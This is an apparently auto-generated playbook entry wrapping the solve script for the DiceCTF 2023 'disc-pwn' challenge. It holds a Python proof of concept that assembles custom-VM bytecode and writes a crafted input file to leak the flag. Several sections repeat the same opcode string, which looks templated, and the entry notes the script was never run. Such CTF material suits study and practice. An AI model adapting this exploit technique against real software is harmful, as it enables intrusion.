# poc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8273E84462D59F8C`
> Repository: DiceGang/dicectf-2023-challenges
> Original path: pwn/disc-pwn/poc/solve.py
> Source: https://github.com/DiceGang/dicectf-2023-challenges/blob/938afcc0a09a2bebedd5d1c18d13b363ff1d54c7/pwn/disc-pwn/poc/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Dicectf 2023 Challenges
**Difficulty:** 

## Description

shellcode! pushc ; load ; keys pushc ; getarr ; swap drop getdict ; pushc drop puts ; retv

## Concept

shellcode! pushc ; load ; keys pushc ; getarr ; swap drop getdict ; pushc drop puts ; retv

## Objective

Use the documented poc script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- poc
- binary_exploitation

## Phases

### analysis: Review the documented script

shellcode! pushc ; load ; keys pushc ; getarr ; swap drop getdict ; pushc drop puts ; retv

**Expected:** The script's inputs and assumptions match the target.

### exploitation: poc

Run the documented poc script with challenge-specific values.

```python
def p32(x):
    return x.to_bytes(4, 'little')

z = 5851

hax = b'marker1234'

code = b''

# shellcode!

# pushc ; load ; keys
code += bytes([36]) + p32(42)

# pushc ; getarr ; swap
code += bytes([5]) + p32(0) + p32(1) + p32(2)

# drop
code += bytes([112])

# getdict ; pushc
code += bytes([44]) + p32(0)

# drop
code += bytes([112])

# puts ; retv
code += bytes([128])

code += (b'z' * (600 - len(code)))

hax += code

def decodeval(x):
    idx = []
    while x != 0:
        r = x % 101
        idx.append(r - 1)
        x //= 101
    return idx

Q = 0x8d

buffer = [0x61] * 200
for i in decodeval(z):
    print(i)
    buffer[i] = Q

f = b'{secr3t_c0d3:1337,hax:"' + hax + b'",flag:"' + bytes(buffer) + b'",magic:{' + bytes([Q]) + b':' + str(z).zfill(5).encode('ascii') + b'}}'

open('./pwn.poc', 'wb').write(f)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `DiceGang/dicectf-2023-challenges`
- Path: `pwn/disc-pwn/poc/solve.py`
- Commit: `938afcc0a09a2bebedd5d1c18d13b363ff1d54c7`
- URL: https://github.com/DiceGang/dicectf-2023-challenges/blob/938afcc0a09a2bebedd5d1c18d13b363ff1d54c7/pwn/disc-pwn/poc/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
